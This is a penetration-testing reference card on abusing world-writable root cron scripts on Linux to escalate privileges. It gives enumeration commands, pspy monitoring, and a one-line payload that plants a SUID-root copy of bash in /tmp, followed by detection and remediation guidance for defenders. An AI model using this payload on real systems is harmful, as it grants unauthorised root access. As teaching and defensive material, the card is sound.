---
id: PE-CRON-WRITABLE
title: "Writable Cron Job / Scheduled Script Abuse"
category: privilege-escalation
attack: ["T1053.003"]
platforms: ["linux"]
tags: ["cron", "crontab", "scheduled-task", "writable-script", "path-hijack"]
tools: ["pspy", "crontab"]
risk: medium
---
# Writable Cron Job / Scheduled Script Abuse

> **ATT&CK:** T1053.003 · **Category:** Privilege Escalation · **Platforms:** linux · **OPSEC risk:** medium

## Overview

Cron runs scheduled jobs, frequently as root. If a root cron job executes a script or binary that is world-writable (or lives in a user-writable directory), or relies on a relative PATH an attacker can hijack, a low-privileged user can inject code that runs as root at the next scheduled interval. pspy exposes cron and other process activity in real time without needing root, revealing jobs that are otherwise not visible to an unprivileged user.

## Commands

```bash
# Enumerate system cron jobs and the scripts/paths they invoke as root.
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.d/* /etc/cron.daily /etc/cron.hourly 2>/dev/null
# List the current user's own cron jobs.
crontab -l 2>/dev/null
# Monitor process/cron execution in real time without root to catch root-run jobs and their full command lines (including jobs not in readable crontabs).
./pspy64
# Check whether a script invoked by a root cron job is writable by the current user, or lives in a directory the user can write to.
ls -la <CRON_SCRIPT>
# If the script is writable, append a payload; when root's cron next runs it a SUID-root shell is planted. Then run: /tmp/rootbash -p
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> <CRON_SCRIPT>
```

## Detection & OPSEC

cron logs each job start to syslog/journald (the CRON facility, e.g. /var/log/cron or 'journalctl -u cron'), so job runs are visible even when the injected command is not fully logged. The modified script is an on-disk change caught by file-integrity monitoring, and an auditd watch (-w <CRON_SCRIPT> -p wa) records the write with the attacker's UID. The payload itself - a new SUID binary or a root shell with 'cron -> sh' parentage - is flagged by auditd execve and EDR. Medium noise; FIM on cron scripts and detection of new SUID files are the key signals.

## Remediation

Store cron scripts in root-owned, non-writable directories (0755 root:root) and never reference user-writable paths; set an explicit absolute PATH in crontab and call binaries by full path to prevent PATH hijacking. Restrict who may edit crontabs (cron.allow/cron.deny), apply file-integrity monitoring to /etc/cron*, /var/spool/cron and any script they call, and add auditd watches on those paths. Review scheduled jobs regularly for writable targets.

## References

- https://attack.mitre.org/techniques/T1053/003/
- https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html
- https://github.com/DominicBreuker/pspy

